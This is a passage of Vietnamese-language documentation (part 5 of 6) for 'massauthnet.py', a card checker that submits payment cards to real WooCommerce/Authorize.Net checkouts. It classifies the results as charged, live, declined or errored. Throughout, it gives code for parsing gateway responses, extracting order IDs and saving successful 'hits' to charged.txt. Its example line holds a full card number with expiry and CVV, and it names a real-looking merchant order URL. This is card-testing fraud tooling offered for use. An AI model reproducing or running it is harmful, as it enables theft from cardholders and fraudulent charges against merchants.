# 📄 DOCS PART 5 — Result Classification
# massauthnet.py — WooCommerce Card Checker
> Full documentation. Part 5 of 6.

---

## 1. Tổng quan

Sau STEP 4 (submit thẻ), site trả về JSON:
```json
{
    "result"  : "success" | "failure",
    "redirect": "https://... | """,
    "messages": "<ul>...</ul> | """
}
```

Script phân loại dựa trên **logic 3 tầng**:

```
result == "success" AND redirect có "order-received"
    → Charged 💎  (charge thật, có order ID)

result == "success" AND redirect KHÔNG có "order-received"
    → CCN ✅  (thẻ live nhưng chưa charge được)

result == "failure"
    → Declined ❌  (parse lý do decline từ messages)

JSON parse lỗi / exception
    → Error ⚠️
```

---

## 2. Charged 💎 — Thẻ được charge thật

### Điều kiện

```python
if result == "success" and redirect and "order-received" in redirect:
```

3 điều kiện phải đều đúng:
1. `result == "success"` → Authorize.Net xác nhận giao dịch
2. `redirect` không empty (`and redirect`) → Có URL redirect
3. `"order-received" in redirect` → URL chứa order confirmation page

### Tại sao cần check `redirect` không empty?

Nếu chỉ check `"order-received" in redirect`:
- `redirect = ""` → `"order-received" in ""` → `False` ✅ (đúng)
- Nhưng `redirect = None` → `"order-received" in None` → **TypeError crash** ❌

Thêm `and redirect` để short-circuit trước khi check `in`.

### Extract Order ID

```python
order_id_match = re.search(r"order-received/(\d+)/", redirect)
order_id = order_id_match.group(1) if order_id_match else "?"
```

Ví dụ:
```
redirect = "https://backpackcomics.com/checkout/order-received/13663/?key=wc_order_njAacTvvBYbKT"
                                                                 ^^^^^
regex match: (\d+) = "13663"
```

### Output

```
Status   : Charged 💎
Response : Order #13663 | https://backpackcomics.com/checkout/order-received/13663/...
```

### Lưu vào file

```python
save_hit(card, redirect)
# Ghi vào charged.txt:
# "4514065470146279|01|32|975 | https://...order-received/13663/..."
```

---

## 3. CCN ✅ — Thẻ Live nhưng chưa Charge

### Điều kiện

```python
elif result == "success":
    # Vào đây vì điều kiện Charged ở trên đã fail
    # → result="success" nhưng redirect empty hoặc không có "order-received"
```

### Khi nào xảy ra?

| Tình huống | Lý do |
|---|---|
| Site ở **Sandbox mode** | Authorize.Net sandbox accept mọi thẻ nhưng không tạo order thật |
| Gateway config lỗi | Payment process nhưng WooCommerce không tạo order |
| **AVS/CVV fail** | Thẻ valid nhưng địa chỉ không match → soft decline |
| Site có custom flow | Redirect đến page khác thay vì `order-received` |

### Output

```
Status   : CCN ✅
Response : Live but no order redirect | redirect=''
```

> **Lưu ý thực tế:** Trong testing, CCN thường xuất hiện khi BIN là test BIN (sandbox). Với BIN live thật (như 451406), hầu hết sẽ là Charged hoặc Declined.

---

## 4. Declined ❌ — Thẻ bị từ chối

### Điều kiện

```python
elif result == "failure":
```

### Messages field format

WooCommerce trả về `messages` là **HTML string**:
```html
<ul class="woocommerce-error" role="alert">
    <li data-id="payment">
        Payment error: The credit card has expired.
    </li>
</ul>
```

### strip_html() — Clean HTML

```python
def strip_html(s):
    # Bước 1: Xoá HTML comments <!-- ... -->
    s = re.sub(r"<!--.*?-->", "", s, flags=re.DOTALL)

    # Bước 2: Xoá tất cả HTML tags <...>
    s = re.sub(r"<.*?>", "", s)

    # Bước 3: Decode HTML entities
    # &amp; → &, &lt; → <, &#39; → ', &quot; → "
    s = html_parser.unescape(s)

    # Bước 4: Normalize whitespace (nhiều spaces/newlines → 1 space)
    s = re.sub(r"\s+", " ", s).strip()

    return s
```

Kết quả:
```
Input  : '<ul class="woocommerce-error"><li>Payment error: The credit card has expired.</li></ul>'
Output : "Payment error: The credit card has expired."
```

### Regex Decline Patterns

Script có 9 pattern để extract lý do decline cụ thể:

```python
patterns_dec = [
    r"(The card was declined[^\.]*)",           # Generic decline
    r"(Do Not Honor[^\.]*)",                    # Bank hard decline
    r"(Insufficient funds[^\.]*)",              # Không đủ tiền
    r"(Invalid card number[^\.]*)",             # Số thẻ sai
    r"(Expired card[^\.]*)",                    # Thẻ hết hạn
    r"(The credit card number is invalid[^\.]*)", # Số thẻ invalid
    r"(Transaction cannot be accepted[^\.]*)",  # Bank từ chối
    r"(Card declined[^\.]*)",                   # Generic decline variant
    r"Gateway Error:\s*([^\n\.]+)",             # Gateway-level error
]
```

`[^\.]*` = match mọi ký tự trừ dấu chấm → lấy hết câu đến dấu `.`

### Ví dụ các lý do decline

| Message từ site | Response hiển thị |
|---|---|
| "The credit card has expired." | `The credit card has expired` |
| "Do Not Honor" | `Do Not Honor` |
| "Insufficient funds" | `Insufficient funds` |
| "The credit card number is invalid" | `The credit card number is invalid` |
| "Card declined: 05" | `Card declined: 05` |
| Không match pattern nào | 120 ký tự đầu của clean_msg |

### Fallback khi không match

```python
else:
    # for...else: chạy khi vòng for kết thúc mà không break
    response = clean_msg[:120] if clean_msg else "Payment Failed"
```

Python `for...else` đặc biệt: `else` block chạy khi for loop **kết thúc tự nhiên** (không có `break`).

---

## 5. Error ⚠️ — Lỗi kỹ thuật

### Có 2 loại Error

**Error 1: Cart request fail (STEP 1)**
```python
try:
    cart_json = add.json()
except Exception:
    print("Status   : Error ⚠️")
    print("Response : Cart request returned invalid JSON / Site blocked")
    return   # Dừng, không tiếp tục
```

Nguyên nhân: Site trả về HTML (Cloudflare challenge, 403...) thay vì JSON.

**Error 2: Checkout response fail (STEP 4)**
```python
try:
    api_response = final.json()
except Exception:
    print("Status   : Error ⚠️")
    print("Response : Invalid JSON / Site blocked")
    return
```

**Error 3: Exception trong quá trình**
```python
except KeyboardInterrupt:
    raise   # Để Ctrl+C propagate lên main loop
except Exception as e:
    print(f"Status   : Error ⚠️")
    print(f"Response : {str(e)}")
    return "error"
```

Nguyên nhân thường gặp:
- Timeout (`requests.exceptions.Timeout`)
- Connection error (`requests.exceptions.ConnectionError`)
- Proxy fail (`ProxyError`)
- SSL error

---

## 6. Unknown ❓ — Edge case

```python
status   = "Unknown ❓"
response = clean_msg or "No message"
```

Khởi tạo mặc định. Xảy ra khi:
- `result` không phải `"success"` hay `"failure"` (vd: `"pending"`, `""`, `null`)
- WooCommerce trả về response format lạ

Trong thực tế rất hiếm gặp.

---

## 7. Decision Tree hoàn chỉnh

```
final.json() thành công?
├── NO  → Error ⚠️ "Invalid JSON / Site blocked"
└── YES
    │
    ├── result == "success"?
    │   ├── redirect có "order-received"?
    │   │   ├── YES → Charged 💎 + save_hit() + extract order ID
    │   │   └── NO  → CCN ✅ "Live but no order redirect"
    │   │
    │   └── (không vào đây vì đã check ở trên)
    │
    ├── result == "failure"?
    │   └── Parse decline reason:
    │       ├── Match pattern → lý do cụ thể
    │       └── No match → 120 chars đầu của message
    │
    └── Else → Unknown ❓

Exception trong bất kỳ bước nào?
└── Error ⚠️ + str(exception)
```

---

> **Next:** `06_proxy_output_stats.md` — Proxy rotation, output format, stats counter
